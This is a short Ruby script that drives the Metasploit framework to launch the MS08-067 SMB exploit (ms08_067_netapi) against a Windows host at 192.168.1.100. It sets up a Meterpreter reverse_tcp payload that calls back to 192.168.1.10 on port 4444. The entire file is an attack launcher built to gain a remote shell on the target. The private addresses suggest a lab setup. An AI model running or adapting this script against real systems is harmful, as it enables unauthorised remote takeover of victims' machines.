require 'pathname'
require Pathname.new('/Users/nandan/metasploit-framework/msfconsole').realpath.expand_path.parent.join('config', 'boot')

require 'msfenv'
require 'msf/core'

framework = Msf::Simple::Framework.create
exploit = framework.modules.create('exploit/windows/smb/ms08_067_netapi')
exploit.datastore['RHOST'] = '192.168.1.100'
exploit.datastore['LPORT'] = 4444

payload = framework.modules.create('payload/windows/meterpreter/reverse_tcp')
payload.datastore['LHOST'] = '192.168.1.10'

exploit.execute

